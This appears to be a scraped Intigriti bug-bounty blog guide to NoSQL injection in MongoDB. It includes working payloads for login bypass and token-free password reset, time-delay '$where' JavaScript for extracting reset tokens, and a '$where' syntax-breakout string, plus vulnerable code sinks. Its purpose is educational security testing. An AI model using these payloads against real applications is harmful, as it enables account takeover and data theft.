---
title: "NoSQLi: A complete guide to exploiting advanced NoSQL injection vulnerabilities"
author: blackbird-eu (Intigriti)
url: https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-nosql-injection-nosqli-vulnerabilities
date_published: 2025-04-27
date_scraped: 2026-11-28
platform: personal-blog
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below (cookie boilerplate stripped). Candidate #05. SQLi-vs-NoSQLi contrast, real code sinks, time-delay exfil, $where JS exec, second-order. -->

# Intigriti advanced NoSQLi guide

NoSQLi is relatively EASIER to exploit than SQLi, but devs overlook it (false belief that NoSQL resists injection). NoSQL DBs: MongoDB, Redis (key-value cache), Elasticsearch, Apache CouchDB (REST HTTP API), Cloudflare KV / Amazon DynamoDB (serverless KV).

## NoSQLi root cause
Same as SQLi: direct concatenation of unsanitized user input into a DB query. Impact: auth bypass (operator injection), record changes, data extraction, record delete/create, DoS, and in severe cases system command execution.

## SQLi vs NoSQLi (the key contrast)
SQL login: `SELECT * FROM customers WHERE customer_email = '...' AND password = 'hunter2'` -> SQLi payload `customer_email=...'+AND+TRUE;+--`.
NoSQL equivalent: `db.customers.findOne({ customer_email: '...', password: 'hunter2' })`. Operators like `$gt` filter by value. Auth bypass with JSON body:
```
{ "customer_email": "customer@example.com", "password": { "$gt": "" } }
```
(`$gt:""` matches any non-empty password -> sign in without the password.)

## Identify
Break the syntax OR inject an operator, observe response changes (content length, status code, headers). Fuzz every input with:
```
$ { } \ " ` ; %00
```
Map the DB first (non-standard syntaxes). Focus = MongoDB.

## Exploit: auth bypass via operator injection (real sink)
Password-reset route concatenates the reset token into the query:
```js
const token = await db.collection('auth-tokens').findOne({
  email: email, resetPasswordToken: resetToken,
  resetPasswordExpires: { $gt: Date.now() }
});
```
Bypass (reset any account without the token):
```
{ "email": "admin@example.com", "token": {"$ne": null}, "newPassword": "hunter2" }
```
Operators: `$regex`, `$where` (JS expr), `$exists`, `$eq`, `$ne`, `$gt`.
**form-data variant (parameter arrays):** `email=admin@example.com&token[$ne]=null&newPassword=hunter2`.

## Advanced: extract data with time delays
Using `$where` to inject conditional-delay JS:
```
{ "email": "admin@example.com",
  "token": { "$where": "if(this.token.startsWith('a')) {sleep(5000); return true;} else {return true;}" },
  "password": "hunter2" }
```
~5s delay if the token starts with 'a'. (Trigger a reset request first; then brute the full token char by char.)

## Advanced: server-side JS execution via syntax injection
Sink that concatenates into `$where`:
```js
const subscriber = await db.collection('subscribers').findOne({
  $where: 'this.email == ' + email + ' && this.unsubscribeToken == ' + unsubscribeToken
});
```
Payload (unsubscribe everyone - matches all, drops the token requirement):
```
email=user@example.com'+||+TRUE;//&token=
```
-> `this.email == 'user@example.com' || TRUE; // && this.unsubscribeToken ==`. If input reaches `$where`, break out and run arbitrary JS to change/exfiltrate fields.

## Second-order NoSQLi
Unsanitized input stored (e.g. a queue/message service) without immediate execution, then later retrieved and used unsafely in a DB query -> NoSQLi at the sink. Harder to detect; still worth testing.

## Conclusion
NoSQL is NOT immune to injection. Lack of input validation -> severe impact.
